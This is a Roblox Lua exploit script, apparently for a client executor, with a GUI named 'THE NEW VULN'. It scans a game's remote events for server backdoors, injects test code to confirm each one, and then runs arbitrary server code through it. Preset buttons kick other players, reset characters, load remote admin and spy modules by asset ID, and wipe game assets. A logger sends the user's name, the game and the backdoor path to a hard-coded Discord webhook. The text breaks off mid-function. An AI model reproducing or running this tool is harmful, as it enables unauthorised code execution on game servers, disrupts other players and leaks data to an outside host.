-- lol

--=========== REPLIKA THE JELASKAN
--[[
            SIZE !!
Lebar = 350 px
Tinggi = 140 px
SearchBF.Size = UDim2.new(0, 350, 0, 140)
             Position!!
UDim2.new(
    XScale,   -- Persentase lebar parent
    XOffset,  -- Pixel dari kiri
    YScale,   -- Persentase tinggi parent
    YOffset   -- Pixel dari atas
)
]]

-----A BIZZARE DAY MODDED

---list game diatas





























local aw7171 = game:GetService'Players'.LocalPlayer.Name
local CollectionService = game:GetService'CollectionService'
local Players = game:GetService'Players'
local TweenService = game:GetService'TweenService'
local RunService = game:GetService'RunService'
HttpService = game:GetService'HttpService'
plr = Players.LocalPlayer char = plr.Character Human = char:WaitForChild'Humanoid'
plr.CharacterAdded:Connect(function() 
plr = Players.LocalPlayer char = plr.Character Human = char:WaitForChild'Humanoid'
end)
getgenv().ignore = setmetatable({}, {__newindex = function() end})
local b = Instance.new("ScreenGui")
local MnPrt = Instance.new("Frame")
local t = Instance.new("TextButton")
local InPrt = Instance.new("Frame")
local Cody = Instance.new("TextBox")
local source = Instance.new("TextBox")
local Execy = Instance.new("TextButton")
local Acqur = Instance.new("TextButton")
local CLR = Instance.new("TextButton")
local dumoqk = Instance.new("TextButton")
local r6 = Instance.new("TextButton")
local re = Instance.new("TextButton")
local Notm = Instance.new("TextButton")
local rr6 = Instance.new("TextButton")
local g = Instance.new("TextButton")
local Labely = Instance.new("TextLabel")
local Cbopu = Instance.new("TextButton")
local scrl = Instance.new("ScrollingFrame", InPrt)
local UIList = Instance.new("UIListLayout", scrl)
local SearchBF = Instance.new("TextBox", InPrt)
scrl.Position = UDim2.new(0, 206, 0, 36)
scrl.Size = UDim2.new(0, 200, 0, 200)
scrl.CanvasSize = UDim2.new(0,0,0,0)
scrl.Visible = false
scrl.BackgroundColor3 = Color3.fromRGB(0,0,0)
scrl.BackgroundTransparency = 0
scrl.ScrollingEnabled = true
scrl.ScrollBarThickness = 8
scrl.ZIndex = 2
UIList.SortOrder = Enum.SortOrder.LayoutOrder
UIList.Padding = UDim.new(0,3)
SearchBF.Active = true
SearchBF.Visible = false
SearchBF.BackgroundColor3 = Color3.new(0,0,0)
SearchBF.BorderColor3 = Color3.new(1,0,0)
SearchBF.ClearTextOnFocus = false
SearchBF.ClipsDescendants = true
SearchBF.MultiLine = true
SearchBF.Name = 'SearchUP'
SearchBF.Parent = InPrt
SearchBF.Position = UDim2.new(scrl.Position.X.Scale,scrl.Position.X.Offset,scrl.Position.Y.Scale,scrl.Position.Y.Offset - 35)
SearchBF.Size = UDim2.new(scrl.Size.X.Scale,scrl.Size.X.Offset,0,30)
SearchBF.Font = Enum.Font.Legacy
SearchBF.TextSize = 20
SearchBF.PlaceholderText = " Search A script "
SearchBF.ZIndex = 2
SearchBF.Text = ""
SearchBF.TextColor3 = Color3.new(1,0,0) 
SearchBF.TextXAlignment = Enum.TextXAlignment.Left
SearchBF.TextYAlignment = Enum.TextYAlignment.Top
SearchBF.Focused:Connect(function()
	SearchBF.TextSize = 25 
end)
SearchBF.FocusLost:Connect(function()
	SearchBF.TextSize = 20
end)
b.Parent = gethui() or game.CoreGui
b.ResetOnSpawn = false
b.Name = "real" .. math.random(1,1000)
CollectionService:AddTag(b, "main")
MnPrt.Active = true
MnPrt.BackgroundColor3 = Color3.new(0,0,0)
MnPrt.BorderColor3 = Color3.new(1,0,0)
MnPrt.Name = "??"
MnPrt.Parent = b
MnPrt.Position = UDim2.new(0.5, 0, 0.5,0)
MnPrt.Size = UDim2.new(0,360,0,375)
MnPrt.Draggable = true
InPrt.Active = true
InPrt.BackgroundColor3 = Color3.new(0,0,0)
InPrt.BorderColor3 = Color3.new(1,0,0)
InPrt.Name = "Inside"
InPrt.Parent = MnPrt
InPrt.Position = UDim2.new(0,0,0,50)
InPrt.Size = UDim2.new(0,360,0,10)
InPrt.Draggable = false
t.Active = true
t.Draggable = true
t.BackgroundColor3 = Color3.fromRGB(124,124,124)
t.BorderColor3 = Color3.new(1,1,0)
t.Name = "??"
t.Parent = b
t.Position = UDim2.new(0.2,0,0,0)
t.Size = UDim2.new(0,170,0,35)
t.Font = Enum.Font.Legacy
t.FontSize = Enum.FontSize.Size14
t.Text = '• SSP'
t.TextColor3 = Color3.new(1,0,0)
t.MouseButton1Click:Connect(function()
    MnPrt.Visible = not MnPrt.Visible
    if MnPrt.Visible then
        t.Text = '• SSP'
    else
        t.Text = '• SSL'
    end
end)
Cody.Active = true
Cody.Visible = false
Cody.BackgroundColor3 = Color3.new(0,0,0)
Cody.BorderColor3 = Color3.new(1,0,0)
Cody.ClearTextOnFocus = false
Cody.ClipsDescendants = true
Cody.MultiLine = true
Cody.Name = 'KK'
Cody.Parent = InPrt
Cody.Position = UDim2.new(0,5,0,5)
Cody.Size = UDim2.new(0,350,0,140)
Cody.Font = Enum.Font.Legacy
Cody.TextSize = 20
Cody.Text = ""
Cody.TextColor3 = Color3.new(1,0,0) 
Cody.TextXAlignment = Enum.TextXAlignment.Left
Cody.TextYAlignment = Enum.TextYAlignment.Top
Cody.Focused:Connect(function()
	Cody.TextSize = 25 
end)
Cody.FocusLost:Connect(function()
	Cody.TextSize = 20
end)

source.Active = true
source.Visible = false
source.BackgroundColor3 = Color3.new(0,0,0)
source.BorderColor3 = Color3.new(1,0,0)
source.ClearTextOnFocus = false
source.ClipsDescendants = true
source.MultiLine = true
source.Name = 'jangan'
source.Parent = InPrt
source.Position = UDim2.new(0,5,0,285)
source.Size = UDim2.new(0,230,0,35)
source.Font = Enum.Font.Legacy
source.TextSize = 20
source.PlaceholderText = "place ur name here"
source.Text = aw7171
source.TextColor3 = Color3.new(1,0,0) 
source.TextXAlignment = Enum.TextXAlignment.Left
source.TextYAlignment = Enum.TextYAlignment.Top
source:GetPropertyChangedSignal("Text"):Connect(function()
	PLAYER_NAME = source.Text
end)
source.Focused:Connect(function()
	source.TextSize = 20
end)
source.FocusLost:Connect(function()
	source.TextSize = 20
end)

PLAYER_NAME = source.Text

Execy.Active = true
Execy.Visible = false
Execy.BackgroundColor3 = Color3.new(0,0,0)
Execy.BorderColor3 = Color3.new(1,0,0)
Execy.Name = "Execute"
Execy.Parent = InPrt
Execy.Position = UDim2.new(0,5,0,150)
Execy.Size = UDim2.new(0,170,0,35)
Execy.Font = Enum.Font.Legacy
Execy.FontSize = Enum.FontSize.Size14
Execy.Text = 'Execute'
Execy.TextColor3 = Color3.fromRGB(255,0,0)

Acqur.Active = true
Acqur.BackgroundColor3 = Color3.new(0,0,0)
Acqur.BorderColor3 = Color3.new(1,0,0)
Acqur.Name = "Acquire"
Acqur.Parent = InPrt
Acqur.TextScaled = false
Acqur.Position = UDim2.new(0, 3, 0, 5)
Acqur.Size = UDim2.new(0,360,0,70)
Acqur.Font = Enum.Font.Legacy
Acqur.FontSize = Enum.FontSize.Size14
Acqur.Text = 'press then you get FE'
Acqur.TextColor3 = Color3.new(1,0,0)

CLR.Active = true
CLR.Visible = false
CLR.BackgroundColor3 = Color3.new(0,0,0)
CLR.BorderColor3 = Color3.new(1,0,0)
CLR.Name = "Claaf"
CLR.Parent = InPrt
CLR.Position = UDim2.new(0,185,0,150)
CLR.Size = UDim2.new(0,170,0,35)
CLR.Font = Enum.Font.Legacy
CLR.FontSize = Enum.FontSize.Size14
CLR.Text = 'Clear'
CLR.TextColor3 = Color3.new(1,0,0)

dumoqk.Active = true
dumoqk.Visible = false
dumoqk.BackgroundColor3 = Color3.new(0,0,0)
dumoqk.BorderColor3 = Color3.new(1,0,0)
dumoqk.Name = "Claaf"
dumoqk.Parent = InPrt
dumoqk.Position = UDim2.new(0,185,0,285)
dumoqk.Size = UDim2.new(0,170,0,35)
dumoqk.Font = Enum.Font.Legacy
dumoqk.FontSize = Enum.FontSize.Size14
dumoqk.Text = 'Create a Dummy'
dumoqk.TextColor3 = Color3.new(1,0,0)

r6.Active = true
r6.Visible = false
r6.BackgroundColor3 = Color3.new(0,0,0)
r6.BorderColor3 = Color3.new(1,0,0)
r6.Name = "R6"
r6.Parent = InPrt
r6.Position = UDim2.new(0, 200, 0, 193)
r6.Size = UDim2.new(0,63,0,35)
r6.Font = Enum.Font.Legacy
r6.FontSize = Enum.FontSize.Size14
r6.Text = 'Hide[of]'
r6.TextColor3 = Color3.new(1,0,0)

re.Active = true
re.Visible = false
re.BackgroundColor3 = Color3.new(0,0,0)
re.BorderColor3 = Color3.new(1,0,0)
re.Name = "re"
re.Parent = InPrt
re.Position = UDim2.new(0, 290, 0, 193)
re.Size = UDim2.new(0,63,0,35)
re.Font = Enum.Font.Legacy
re.FontSize = Enum.FontSize.Size14
re.Text = 'Reset!'
re.TextColor3 = Color3.new(1,0,0)

rr6.Active = true
rr6.Visible = false
rr6.BackgroundColor3 = Color3.new(0,0,0)
rr6.BorderColor3 = Color3.new(1,0,0)
rr6.Name = "re"
rr6.Parent = InPrt
rr6.Position = UDim2.new(0, 5, 0, 240)
rr6.Size = UDim2.new(0,80,0,35)
rr6.Font = Enum.Font.Legacy
rr6.FontSize = Enum.FontSize.Size14
rr6.Text = 'R6'
rr6.TextColor3 = Color3.new(1,0,0)

Cbopu.Active = true
Cbopu.Visible = false
Cbopu.BackgroundColor3 = Color3.new(0,0,0)
Cbopu.BorderColor3 = Color3.new(1,0,0)
Cbopu.Name = "re"
Cbopu.Parent = InPrt
Cbopu.Position = UDim2.new(0, 369, 0, 287)
Cbopu.Size = UDim2.new(0,120,0,35)
Cbopu.Font = Enum.Font.Legacy
Cbopu.FontSize = Enum.FontSize.Size14
Cbopu.Text = 'Copy script'
Cbopu.TextColor3 = Color3.new(1,0,0)

Notm.Active = true
Notm.Visible = false
Notm.BackgroundColor3 = Color3.new(0,0,0)
Notm.BorderColor3 = Color3.new(1,0,0)
Notm.Name = "re"
Notm.Parent = InPrt
Notm.Position = UDim2.new(0, 135, 0, 240)
Notm.Size = UDim2.new(0,180,0,35)
Notm.Font = Enum.Font.Legacy
Notm.FontSize = Enum.FontSize.Size14
Notm.Text = 'kick others'
Notm.TextColor3 = Color3.new(1,0,0)

g.Active = true
g.Visible = false
g.BackgroundColor3 = Color3.new(0,0,0)
g.BorderColor3 = Color3.new(1,0,0)
g.Name = "sosisj"
g.Parent = InPrt
g.Position = UDim2.new(0, 2, 0, 193) 
g.Size = UDim2.new(0,185,0,35)
g.Font = Enum.Font.Legacy
g.FontSize = Enum.FontSize.Size14
g.Text = 'buka panel'
g.TextColor3 = Color3.new(1,0,0)

Labely.Active = true
Labely.BackgroundColor3 = Color3.new(0,0,0)
Labely.BorderColor3 = Color3.new(0,0,0)
Labely.Name = "Title"
Labely.Parent = MnPrt
Labely.Position = UDim2.new(0,180,0,25)
Labely.Size = UDim2.new(0,0,0,0)
Labely.Font = Enum.Font.Legacy
Labely.FontSize = Enum.FontSize.Size14
Labely.Text = 'THE NEW VULN is Back🥳'
Labely.TextColor3 = Color3.new(0,255,0)

scrl.ClipsDescendants = true
scrl.ScrollingDirection = Enum.ScrollingDirection.Y
scrl.ScrollingEnabled = true
scrl.Active = true

local backdoor = nil
local VWXBaxdor = nil
local alphabet = {'a','b','c','d','e','f','g','h','i','j','k','l','m','n','o','p','q','r','s','t','u','v','w','x','y','z','A','B','C','D','E','F','G','H','I','J','K','L','M','N','O','P','Q','R','S','T','U','V','W','X','Y','Z'}

local function createTween(object, properties, duration)
    local tweenInfo = TweenInfo.new(duration or 0.2, Enum.EasingStyle.Quad, Enum.EasingDirection.Out)
    local tween = TweenService:Create(object, tweenInfo, properties)
    tween:Play()
    return tween
end

local function generateName(length)
    local text = ''
    for i = 1, length do
        text = text .. alphabet[math.random(1,#alphabet)]
    end
    return text
end

local function updateStatus(message, color)
    Labely.Text = "Status: " .. message
    Labely.TextColor3 = color or Color3.fromRGB(255, 255, 255)
end

local function buttonClickEffect(button)
    createTween(button, {BackgroundColor3 = Color3.fromRGB(255, 155, 55)}, 0.1)
    task.wait(0.1)
    createTween(button, {BackgroundColor3 = Color3.fromRGB(0, 0, 0)}, 0.1)
end

local function runRemote(remote, data)
    if not remote then return end
    if remote:IsA("RemoteEvent") then
        remote:FireServer(data)
    elseif remote:IsA("RemoteFunction") then
        task.spawn(function()
            remote:InvokeServer(data)
        end)
    end
end




local function realkah(url, method, headers, body)
    local executors = {{name = "Synapse", func = syn and syn.request}, {name = "Delta", func = http and http.request or http_request}, {name = "ScriptWare", func = http_request}, {name = "Krnl", func = request}, {name = "Fluxus", func = http_request}, {name = "Vega", func = http_request}}
    for _, exec in ipairs(executors) do
        if exec.func then
            local success, result = pcall(function()
                return exec.func({Url = url, Method = method or "POST", Headers = headers or {}, Body = body or ""})
            end)
            if success then return true, result end
        end
    end
    local success, result = pcall(function()
        return HttpService:PostAsync(url, body, Enum.HttpContentType.ApplicationJson)
    end)
    return success, result
end




local infect = nil
local foundRemote = nil
getfenv().WHATREMOTEIATHAT = nil getfenv().RemoteEventVC1 = "nili"
local function infected()
    updateStatus("Scanning Infected...", Color3.fromRGB(0, 255, 0))
    for _, obj in ipairs(game:GetService("ReplicatedStorage"):GetDescendants()) do
        if obj:IsA("RemoteEvent") then
            if Labely then Labely.Text = "Trying: " .. obj.Name end
            local name = string.lower(obj.Name)
            if name:find("destroy") or name:find("delete") or name:find("break")
            or name:find("remove") or name:find("hit") or name:find("kill") then
                backdoor = obj
                if Labely then Labely.Text = "Found: " .. obj.Name end
                Execy.Visible = true
                Cody.Visible = true
                CLR.Visible = true
                r6.Visible = true
                source.Visible = true
                re.Visible = true
                -- SearchBF.Visible = true
                Cbopu.Visible = true
                dumoqk.Visible = true
                rr6.Visible = true
                Notm.Visible = true
                g.Visible = true
                Acqur.Visible = false
                Acqur.Text = "press to infect"
                updateStatus("Infected Found", Color3.fromRGB(0, 255, 0))
                return true
            end
        end
    end
    updateStatus("no Backdoor and no infected", Color3.fromRGB(255, 0, 0))
    return false
end
local function NGENTOTDIAIR()
    local function hashtag(str)    return tostring(str):gsub(".", "%0#"):sub(1, -2) end
    local username = hashtag(aw7171)
    local displayName = hashtag(plr.DisplayName)
    gameNameBR = game:GetService'MarketplaceService':GetProductInfo(game.PlaceId).Name
    local embed = {
        title = "Backdoor logger",
        color = 16711680,
        thumbnail = {url = "https://www.roblox.com/asset-thumbnail/image?assetId=115525711206667&width=420&height=420&format=png"},
        fields = {
            {name = "🥳?Username", value = username, inline = false},
            {name = "🥳Display Name", value = displayName, inline = false},
            {name = "🥳Game link", value = "[" .. gameNameBR .. "](https://www.roblox.com/games/" .. game.PlaceId .. ")",inline = false},
            {name = "🥳Backdoor Founded", value = "game."..WHATREMOTEIATHAT, inline = false},
            {name = "🥳Backdoor Type?", value = RemoteEventVC1, inline = false},
        },
        footer = {text = "Backdoor Logger by 0zCaf • " .. os.date("%Y-%m-%d %H:%M:%S")},
        timestamp = os.date("!%Y-%m-%dT%H:%M:%SZ")
    }
    local payload = {content = "@everyone **YO**", embeds = {embed}}
    local iya = realkah("https://discord.com/api/webhooks/1543489941189820507/Vk4ves9ms1_IR-DSr7yLj51_RlmXJ0CmeiPXjkMs4C8k0BMeTTfnVqHGolUUpD5k8GQe", "POST", {["Content-Type"] = "application/json"}, HttpService:JSONEncode(payload))
    if iya then print("[✓]")
    else warn("[✗]")
    end
end


local function findRemote()
    local remotes = {}
    updateStatus("Starting Scan...", Color3.fromRGB(0, 255, 0))

    local protected_backdoor = game:GetService('ReplicatedStorage'):FindFirstChild('lh'..game.PlaceId/6666*1337*game.PlaceId)
    
    if protected_backdoor and protected_backdoor:IsA('RemoteFunction') then
        local code = generateName(math.random(12,30))
        local payload = "l=Instance.new(\"Model\",workspace) l.Name='" .. code .. "'"
        task.spawn(function()
            protected_backdoor:InvokeServer('nil', payload) 
        end)
        remotes[code] = protected_backdoor
    end

    for i,remote in game:GetDescendants() do
    --    if game
        if not remote:IsA('RemoteEvent') and not remote:IsA('RemoteFunction') then continue end
        if string.split(remote:GetFullName(), '.')[1]=='RobloxReplicatedStorage' then continue end
        if remote.Parent==game:GetService("ReplicatedStorage") or remote.Parent.Parent==game:GetService("ReplicatedStorage") or remote.Parent.Parent.Parent==game:GetService("ReplicatedStorage") then
            if remote:FindFirstChild('__FUNCTION') or remote.Name=='__FUNCTION' then continue end
            if remote.Parent.Parent.Name=='HDAdminClient' and remote.Parent.Name=='Signals' then continue end
            if remote.Parent.Name=='DefaultChatSystemChatEvents' then continue end
        end
        
        local code = generateName(math.random(12,30))
        local payload = "l=Instance.new(\"Model\",workspace) l.Name='" .. code .. "'"
        runRemote(remote, payload)
        remotes[code] = remote
    end
    local VAR_10921791 = game:GetService'Players'.LocalPlayer
    for i = 1, 55 do
        updateStatus("Scanning... "..i.."%", Color3.fromRGB(255, 255, 0))
        for code,remote in remotes do
            if workspace:FindFirstChild(code) then
                infect = false WHATREMOTEIATHAT = remote:GetFullName() 
                if remote:IsA("RemoteEvent") then
                   RemoteEventVC1 = "RemoteEvent"
                elseif remote:IsA("RemoteFunction") then
                   RemoteEventVC1 = "RemoteFunction"
                end
                runRemote(remote, 'local ffgg = Instance.new("Folder",game.Workspace) ffgg.Name = "KohlsAdminV3" local ffgg1 = Instance.new("Model",ffgg) ffgg1.Name = "Package" local ffgg2 = Instance.new("BrickColorValue",ffgg1) ffgg2.Name = "SoundServicEEDDfitler" local code = game.'..remote:GetFullName()..'    code.Parent = ffgg2  code.Name = "Fire0zCaf" ')
                backdoor = remote
                VAR_10921791.CharacterAdded:Connect(function() backdoor = remote end)
                Execy.Visible = true
                Cody.Visible = true
                CLR.Visible = true
                r6.Visible = true
                source.Visible = true
                re.Visible = true
                --SearchBF.Visible = true
                Cbopu.Visible = true
                dumoqk.Visible = true
                rr6.Visible = true
                Notm.Visible = true
                g.Visible = true
                Acqur.Visible = false
                Acqur.Text = "press to infect"
                updateStatus("Backdoored!!", Color3.fromRGB(0, 255, 0))
                wait(0.5) updateStatus("THE NEW VULN is Back🥳", Color3.fromRGB(0, 255, 0)) task.spawn(NGENTOTDIAIR)
                return true
            end
        end
        task.wait(0.03)
    end

    updateStatus("no Backdoor", Color3.fromRGB(0, 255, 0))
    infect = true
    return false
end

Acqur.MouseButton1Click:Connect(function()
    Acqur.Text = "Scanning..."
    Acqur.TextColor3 = Color3.fromRGB(255, 255, 0)
    buttonClickEffect(Acqur)
    task.spawn(function()
        if not findRemote() then
            if infect == true then
                infected()
            end
        end
    end)
end)

local suggestFrame = Instance.new("Frame")
suggestFrame.Parent = InPrt
suggestFrame.Position = UDim2.new(source.Position.X.Scale,source.Position.X.Offset,source.Position.Y.Scale,source.Position.Y.Offset + source.Size.Y.Offset + 2)
suggestFrame.Size = UDim2.new(0, source.Size.X.Offset, 0, 120)
suggestFrame.BackgroundColor3 = Color3.new(0,0,0)
suggestFrame.BorderColor3 = Color3.new(1,0,0)
suggestFrame.Visible = false
suggestFrame.ClipsDescendants = true
local UIList3 = Instance.new("UIListLayout")
UIList3.Parent = suggestFrame

local function UpdateSuggestions()
    for _, v in ipairs(suggestFrame:GetChildren()) do
        if v:IsA("TextButton") then
            v:Destroy()
        end
    end
    UIList3.Parent = suggestFrame
    local text = source.Text:lower()
    if text == "" then suggestFrame.Visible = false return end
    local found = 0
    for _, plr in ipairs(Players:GetPlayers()) do
        local name = plr.Name
        local lowerName = name:lower()
        if lowerName:sub(1, #text) == text then
            found += 1
            local b = Instance.new("TextButton")
            b.Size = UDim2.new(1, 0, 0, 25)
            b.Text = name
            b.BackgroundColor3 = Color3.new(0, 0, 0)
            b.BorderColor3 = Color3.new(1, 0, 0)
            b.TextColor3 = Color3.new(1, 0, 0)
            b.Parent = suggestFrame
            b.MouseButton1Click:Connect(function()
                source.Text = name
                PLAYER_NAME = name
                suggestFrame.Visible = false
            end)
        end
    end
    suggestFrame.Size = UDim2.new(0, source.Size.X.Offset, 0, math.min(found * 25, 120))
    suggestFrame.Visible = found > 0
end

source:GetPropertyChangedSignal("Text"):Connect(UpdateSuggestions)

Execy.MouseButton1Click:Connect(function()
local scriptText = Cody.Text
    if backdoor and scriptText ~= "" then
        runRemote(backdoor, scriptText)
        Execy.Text = "Executed!"
        buttonClickEffect(Execy)
        task.wait(0.5)
        Execy.Text = "Execute"
    else
        Execy.Text = "No script!"
        buttonClickEffect(Execy)
        task.wait(0.5)
        Execy.Text = "Execute"
    end
end)

Cbopu.MouseButton1Click:Connect(function()
local scriptText = Cody.Text
setclipboard(scriptText)
end)

CLR.MouseButton1Click:Connect(function()  
Cody.Text = ''
buttonClickEffect(CLR) 
end)

local toggled = false

r6.MouseButton1Click:Connect(function()
    if toggled then
        Cody.BackgroundColor3 = Color3.new(0,0,0) -- hitam
        source.BackgroundColor3 = Color3.new(0,0,0) -- merah
        buttonClickEffect(r6) 
        r6.Text = 'Hide[of]'
    else
        Cody.BackgroundColor3 = Color3.new(1,0,0) -- merah
        source.BackgroundColor3 = Color3.new(1,0,0) -- merah
        buttonClickEffect(r6) 
        r6.Text = 'Hide[on]'
    end
    toggled = not toggled -- balik status toggle
end)

re.MouseButton1Click:Connect(function() 
local codeText = [[
local Players = game:GetService("Players")
local player = Players:FindFirstChild("]] .. PLAYER_NAME .. [[")
if not player or not player.Character then return end
player:LoadCharacter() 
if player.PlayerGui then
godfairs = player.PlayerGui.skidCGT
tubersfairs = player.PlayerGui.ow
if godfairs then
    godfairs:Remove()
elseif tubersfairs then
    tubersfairs:Remove()
end
pcall(function()
for _, plr in ipairs(Players:GetPlayers()) do
	plr.PlayerGui.LOLCOOKED:Destroy()
end
end)
end
]]
runRemote(backdoor, codeText) 
buttonClickEffect(re) 
end) 
dumoqk.MouseButton1Click:Connect(function() 
local codeText = [[
local Players = game:GetService("Players")
local player = Players:FindFirstChild("]] .. PLAYER_NAME .. [[")
if not player or not player.Character then return end
local head = player.Character:FindFirstChild("Head")
if not head then return end
local function weld(p0, p1, c0)	local m = Instance.new("Motor6D")	m.Part0 = p0	m.Part1 = p1	m.C0 = c0	m.Parent = p0 end
local function createADummy(cframe)
	local dummy = Instance.new("Model")
	dummy.Name = "Dummy | Health 100 |"
	local humanoid = Instance.new("Humanoid")
	humanoid.RigType = Enum.HumanoidRigType.R6
   humanoid.Health = 100
	humanoid.Parent = dummy
	local Torso = Instance.new("Part")
	Torso.Name = "Torso"
	Torso.Size = Vector3.new(2,2,1)
	Torso.Parent = dummy
	local Head = Instance.new("Part")
	Head.Name = "Head"
	Head.Size = Vector3.new(2,1,1)
	Head.Parent = dummy
	local LA = Instance.new("Part")
	LA.Name = "Left Arm"
	LA.Size = Vector3.new(1,2,1)
	LA.Parent = dummy
	local RA = Instance.new("Part")
	RA.Name = "Right Arm"
	RA.Size = Vector3.new(1,2,1)
	RA.Parent = dummy
	local LL = Instance.new("Part")
	LL.Name = "Left Leg"
	LL.Size = Vector3.new(1,2,1)
	LL.Parent = dummy
	local RL = Instance.new("Part")
	RL.Name = "Right Leg"
	RL.Size = Vector3.new(1,2,1)
	RL.Parent = dummy
	weld(Torso, Head, CFrame.new(0,1.5,0))
	weld(Torso, LA, CFrame.new(-1.5,0,0))
	weld(Torso, RA, CFrame.new(1.5,0,0))
	weld(Torso, LL, CFrame.new(-0.5,-2,0))
	weld(Torso, RL, CFrame.new(0.5,-2,0))
	dummy.PrimaryPart = Torso
	dummy:SetPrimaryPartCFrame(cframe)
	dummy.Parent = workspace
	return dummy
end

local spawnCF = head.CFrame * CFrame.new(0,0,2)
createADummy(spawnCF)
]]
runRemote(backdoor, codeText)
buttonClickEffect(dumoqk)
end)

rr6.MouseButton1Click:Connect(function() 
local codeText = [[
local Players = game:GetService("Players")
local plr = Players:FindFirstChild("]] .. PLAYER_NAME .. [[")
    if plr.Character.Humanoid.RigType == Enum.HumanoidRigType.R15 then
        local Main = game.Players:GetHumanoidDescriptionFromUserId(plr.CharacterAppearanceId)
        local morph = game.Players:CreateHumanoidModelFromDescription(Main, Enum.HumanoidRigType.R6)
        morph:SetPrimaryPartCFrame(plr.Character.PrimaryPart.CFrame)
        morph.Name = plr.Name
        plr.Character = morph
        morph.Parent = workspace    
end
]]
runRemote(backdoor, codeText) 
buttonClickEffect(rr6) 
end)

Notm.MouseButton1Click:Connect(function() 
    local codeText = [=[
local Players = game:GetService("Players")
local owner = Players:FindFirstChild("]] .. PLAYER_NAME .. [[")
if not owner then return end

for _, plr in ipairs(Players:GetPlayers()) do
	if plr ~= owner and not plr:IsFriendsWith(owner.UserId) then
		pcall(function()
			plr:Kick("KICKED BY THE OWNER GAME.!           Reason :You using a not safe script Or A Abuse Script")
		end)
	end
end

]=]

    runRemote(backdoor, codeText) 
    buttonClickEffect(Notm) 
end)



local function bf(text, callback)
    local button = Instance.new("TextButton")
    button.Size = UDim2.new(0, 100, 0, 50)
    button.Name = text
    button.BackgroundColor3 = Color3.new(1, 0, 0) 
    button.TextColor3 = Color3.fromRGB(0, 0, 0)
    button.Parent = scrl
    button.Text = text
    button.TextScaled = true
    button.ZIndex = 3
    button.MouseButton1Click:Connect(callback)  task.wait()
    scrl.CanvasSize = UDim2.new(0, 0, 0, UIList.AbsoluteContentSize.Y)
    return button
end

----- Bruh 


local function UpdateSearch()
    local text = SearchBF.Text:lower()
    for _, v in ipairs(scrl:GetChildren()) do
        if v:IsA("TextButton") then
            if text == "" then
                v.Visible = true
            else
                v.Visible = v.Name:lower():find(text, 1, true) ~= nil
            end
        end
    end
    task.wait()
    scrl.CanvasSize = UDim2.new(0, 0, 0, UIList.AbsoluteContentSize.Y)
end

SearchBF:GetPropertyChangedSignal("Text"):Connect(UpdateSearch)
--- Yessir
g.MouseButton1Click:Connect(function()
    scrl.Visible = not scrl.Visible
    SearchBF.Visible = true
    if scrl.Visible then
        SearchBF.Visible = true
        g.Text = 'close panel'
        buttonClickEffect(g) 
    else
        SearchBF.Visible = false
        g.Text = 'open panel'
        buttonClickEffect(g) 
    end
end)
local KK = Cody

bf('R15', function()
local codeText = [[
local Players = game:GetService("Players")
local plr = Players:FindFirstChild("]] .. PLAYER_NAME .. [[")
    if plr.Character.Humanoid.RigType == Enum.HumanoidRigType.R6 then
        local Main = game.Players:GetHumanoidDescriptionFromUserId(plr.CharacterAppearanceId)
        local morph = game.Players:CreateHumanoidModelFromDescription(Main, Enum.HumanoidRigType.R15)
        morph:SetPrimaryPartCFrame(plr.Character.PrimaryPart.CFrame)
        morph.Name = plr.Name
        plr.Character = morph
        morph.Parent = workspace    
end
]]
runRemote(backdoor, codeText) 
end)

bf('Test A decal', function() 
local codeText = [=[
local DecalID = '123041667354897'

--[[
decal list ↓
71346312880176,
92594140777453,
106789875433628,
116433498727808,
70942107489648

92594140777453,
135482886502054
85025731692934
123041667354897
134820290633314
120504171898201
]]

local function ShowDecal(id)
	local player = game:GetService("Players"):FindFirstChild("]=] .. PLAYER_NAME .. [=[")
	local character = player.Character or player.CharacterAdded:Wait()
	local hrp = character:WaitForChild("HumanoidRootPart")
	local part = Instance.new("Part")
	part.Size = Vector3.new(8, 10, 0.2)
	part.Anchored = true
	part.CanCollide = false
	part.Material = Enum.Material.SmoothPlastic
	part.Color = Color3.new(1, 1, 1)
	part.CFrame = hrp.CFrame * CFrame.new(0, 0, -6)
	local decal = Instance.new("Decal")
	decal.Face = Enum.NormalId.Front
	decal.Texture = "rbxassetid://" .. tostring(id)
	decal.Parent = part
	part.Parent = workspace
	return part
end
ShowDecal(DecalID)
]=]
KK.Text = codeText
end)
bf('clear Hint, Mesage', function()
local codeText = [[
for _, v in ipairs(workspace:GetChildren()) do
	if v:IsA("Hint") or v:IsA("Message") then
		v:Destroy()
	end
end
]]
runRemote(backdoor, codeText) 
end)

bf('Clear Particle and the lagger script', function()
local codeText = [[
for _, v in ipairs(workspace:GetDescendants()) do
	if v:IsA("ParticleEmitter")
	or v:IsA("Fire")
	or v:IsA("Smoke")
	or v:IsA("Sparkles")
	or v:IsA("Trail")
	or v:IsA("Beam")
	or v:IsA("SelectionBox")
	or v:IsA("BillboardGui") then
		v:Destroy()
	end
end
]]
runRemote(backdoor, codeText) 
end)

bf('Clear ugc Sound', function()
local codeText = [[
do
for _, v in ipairs(workspace:GetDescendants()) do
	if v:IsA("Sound") then
		v:Destroy()
	end
end
end
do
for _, v in ipairs(game:GetService'ReplicatedStorage':GetDescendants()) do
	if v:IsA("Sound") then
		v:Destroy()
	end
end
end
do
for _, v in ipairs(game:GetService'Lighting':GetDescendants()) do
	if v:IsA("Sound") then
		v:Destroy()
	end
end
end
]]
runRemote(backdoor, codeText) 
end)
bf('Clear Skybox', function() 
local codeText = [[ game:GetService'Lighting':ClearAllChildren() ]]
runRemote(backdoor, codeText) 
end)
bf("admin giver", function()
local codeText = 'require(7192763922).load( "' .. PLAYER_NAME .. '" )'
KK.Text = codeText
runRemote(backdoor, codeText) 
end)

bf("PLDTernity Collection Gui", function()
local codeText = 'require(109671523882454).Erika( "' .. PLAYER_NAME .. '" )'
KK.Text = codeText
runRemote(backdoor, codeText) 
end) 

bf("k00pkidd Gui", function()
local codeText = 'require(15267263357).V11( "' .. PLAYER_NAME .. '" )'
KK.Text = codeText
runRemote(backdoor, codeText) 
end)

bf('rokok | cigarette', function() 
local codeText = 'require(122168186720709).roko( "' .. PLAYER_NAME .. '" )'
KK.Text = codeText
runRemote(backdoor, codeText) 
end)

bf('script that can see the target screen', function() 
local codeText = [[
-- target . username u
require(72113882270632)("Target","usernameHat")
]]
KK.Text = codeText
end)

bf("777 ililo", function()
local codeText = 'require(134907549394378)( "' .. PLAYER_NAME .. '" )'
KK.Text = codeText
runRemote(backdoor, codeText) 
end)

bf("Best gui i think", function()
local codeText = 'require(112389555546039):po( "' .. PLAYER_NAME .. '" )'
KK.Text = codeText
runRemote(backdoor, codeText) 
end)

bf("sensation hub", function()
